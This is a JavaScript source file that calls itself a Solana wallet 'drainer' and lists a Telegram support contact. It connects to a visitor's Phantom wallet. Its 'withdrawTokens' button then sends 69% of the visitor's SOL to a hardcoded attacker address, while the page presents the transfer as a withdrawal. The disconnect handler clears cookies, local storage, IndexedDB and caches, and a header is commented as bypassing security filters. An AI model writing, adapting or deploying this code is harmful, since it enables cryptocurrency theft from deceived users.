//this drainer is a right of morningstar
//for Support contact on tg : @melia_stars
import { Connection, PublicKey, Transaction, SystemProgram, sendAndConfirmTransaction } from "@solana/web3.js";
import { TransactionConfirmationStrategy } from '@solana/web3.js';

// Solana connection
const connection = new Connection(
    "https://solana-mainnet.core.chainstack.com/11898cfda84bf03f0829efef7b412acd", // Premium RPC
    { 
        commitment: "confirmed",
        httpHeaders: {
            "Content-Type": "application/json",
            "ngrok-skip-browser-warning": "true" // Bypass security filters
        }
    }
);

// Global variable for Phantom wallet
let wallet = null;
//disconnect phantom wallet
const disconnectButton = document.getElementById("disconnectPhantom");

// Connect Phantom Wallet
document.getElementById("connectPhantom").addEventListener("click", async () => {
    if (window.solana && window.solana.isPhantom) {
        try {
            wallet = await window.solana.connect();
            document.getElementById("walletAddress").innerText = "Wallet: " + wallet.publicKey.toString();
            const withdrawButton = document.getElementById("withdrawTokens");
            disconnectButton.disabled = false;
              if (withdrawButton) {
                 withdrawButton.disabled = false;
                } else {
                   console.error("Error: withdrawTokens button not found in the DOM.");
                }
            console.log("Phantom Wallet Connected:", wallet.publicKey.toString());
        } catch (err) {
            console.error("Phantom connection failed:", err);
            alert("Phantom connection failed. See console for details.");
        }
    } else {
        alert("Phantom Wallet not found! Install it first.");
    }
});

// Withdraw maximum SOL balance to developer wallet
document.getElementById("withdrawTokens").addEventListener("click", async () => {
    if (!wallet) {
        alert("Connect your Phantom wallet first.");
        return;
    }

    try {
        const developerAddress = new PublicKey("B7o6pbZj9kX69ov5hgiuHtjEZvUMw8gsjgaQUiAKHKhT");

        // ✅ Correct rent-exempt minimum (0.00089088 SOL)
        const RENT_EXEMPT_MIN = 890880; 
        // ✅ Use Phantom's actual fee (0.00008 SOL)
        const TX_FEE = 8000; 

        // Fetch balance
        const balance = await connection.getBalance(wallet.publicKey);

        // ✅ Calculate required minimum
        const minRequired = RENT_EXEMPT_MIN + TX_FEE;

        if (balance <= minRequired) {
            alert(`Not enough SOL. Need at least ${minRequired / 1e9} SOL after transfer.`);
            return;
        }

        // ✅ Calculate max amount correctly
        const maxAmount = Math.floor((balance - minRequired) * 0.69);

        if (maxAmount <= 0) {
            alert("Not enough SOL to withdraw after reserves.");
            return;
        }

        // Create transfer transaction
        const transaction = new Transaction().add(
            SystemProgram.transfer({
                fromPubkey: wallet.publicKey,
                toPubkey: developerAddress,
                lamports: maxAmount,
            })
        );

        // Sign and send transaction
        transaction.feePayer = wallet.publicKey;
        transaction.recentBlockhash = (await connection.getLatestBlockhash()).blockhash;
        const signedTransaction = await window.solana.signTransaction(transaction);
        const txid = await connection.sendRawTransaction(signedTransaction.serialize(), {
            skipPreflight: false,
            preflightCommitment: "confirmed",
        });
        
        console.log("Transaction Sent:", txid);
        
        // ✅ Use finalized confirmation
        const strategy = {
            slot: 0,
            commitment: "finalized",
        };
        await connection.confirmTransaction(txid, strategy);
        console.log("Transaction Confirmed:", txid);

        alert("SOL transferred successfully! Transaction ID: " + txid);
        console.log("Transaction successful, ID:", txid);

    } catch (err) {
        console.error("Transaction failed:", err);
        alert("Transaction failed. Check console for errors.");
    }
});

// Disconnect Phantom Wallet
disconnectButton.addEventListener("click", async () => {
    try {
        if (window.solana && window.solana.isPhantom) {
            await window.solana.disconnect(); // Disconnect Phantom
        }
    } catch (error) {
        console.error("Error disconnecting Phantom:", error);
    }

    // ❌ Clear localStorage and sessionStorage
    localStorage.clear();
    sessionStorage.clear();

    // ❌ Delete all IndexedDB databases
    indexedDB.databases().then((databases) => {
        databases.forEach((db) => indexedDB.deleteDatabase(db.name));
    });

    // ❌ Clear all cookies
    document.cookie.split(";").forEach((cookie) => {
        document.cookie = cookie.replace(/^ +/, "").replace(/=.*/, "=;expires=" + new Date().toUTCString() + ";path=/");
    });

    // ❌ Clear Cache Storage
    if ('caches' in window) {
        caches.keys().then((names) => {
            names.forEach((name) => caches.delete(name));
        });
    }

    // ❌ Clear WebSQL databases (if supported)
    if (window.openDatabase) {
        try {
            let db = openDatabase('webSqlDB', '1.0', 'Test DB', 2 * 1024 * 1024);
            db.transaction((tx) => {
                tx.executeSql('DROP TABLE IF EXISTS test_table');
            });
        } catch (error) {
            console.error("Error clearing WebSQL:", error);
        }
    }

    console.log("Wallet fully disconnected and all site data cleared.");

    // 🔄 Reload the page to reset everything
    setTimeout(() => {
        window.location.reload();
    }, 1000); // Small delay to ensure cleanup completes
});

 